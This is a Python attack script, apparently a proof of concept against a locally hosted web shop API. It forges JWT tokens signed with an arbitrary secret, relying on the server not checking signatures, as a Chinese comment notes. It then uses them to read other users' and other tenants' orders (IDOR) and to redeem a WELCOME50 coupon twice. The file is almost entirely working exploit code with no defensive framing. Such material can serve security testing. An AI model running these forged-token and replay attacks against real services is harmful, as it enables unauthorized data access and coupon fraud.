import base64, json, hmac, hashlib, time, urllib.request

def b64u(b): return base64.urlsafe_b64encode(b).decode().rstrip("=")

def forge(sub, role="user", tenant="t1", secret=b"x"):
    h = b64u(json.dumps({"alg":"HS256","typ":"JWT"},separators=(",",":")).encode())
    p = b64u(json.dumps({"sub":sub,"role":role,"tenant":tenant,"exp":int(time.time())+3600},separators=(",",":")).encode())
    sig = b64u(hmac.new(secret, f"{h}.{p}".encode(), hashlib.sha256).digest())  # 签名不被校验
    return f"{h}.{p}.{sig}"

def req(method, url, token=None, body=None):
    data = json.dumps(body).encode() if body is not None else None
    r = urllib.request.Request(url, data=data, method=method)
    if token: r.add_header("Authorization", "Bearer "+token)
    if data: r.add_header("Content-Type","application/json")
    try:
        with urllib.request.urlopen(r) as resp:
            return resp.status, resp.read().decode()
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode()

BASE="http://127.0.0.1:8890"
alice=forge("alice","user","t1")
bob=forge("bob","user","t2")
print("ALICE_TOKEN=",alice)
print("BOB_TOKEN=",bob)

print("\n===== IDOR =====")
for tok,name,oid in [(alice,"alice",2),(alice,"alice",3),(bob,"bob",1),(alice,"alice",1)]:
    st,b = req("GET", f"{BASE}/api/orders/{oid}", tok)
    print(f"[{name} -> orders/{oid}] status={st}\n{b}\n")

print("===== COUPON REPLAY (alice) =====")
for i in range(1,3):
    st,b = req("POST", f"{BASE}/api/coupon/redeem", alice, {"code":"WELCOME50"})
    print(f"[alice redeem #{i}] status={st}\n{b}\n")
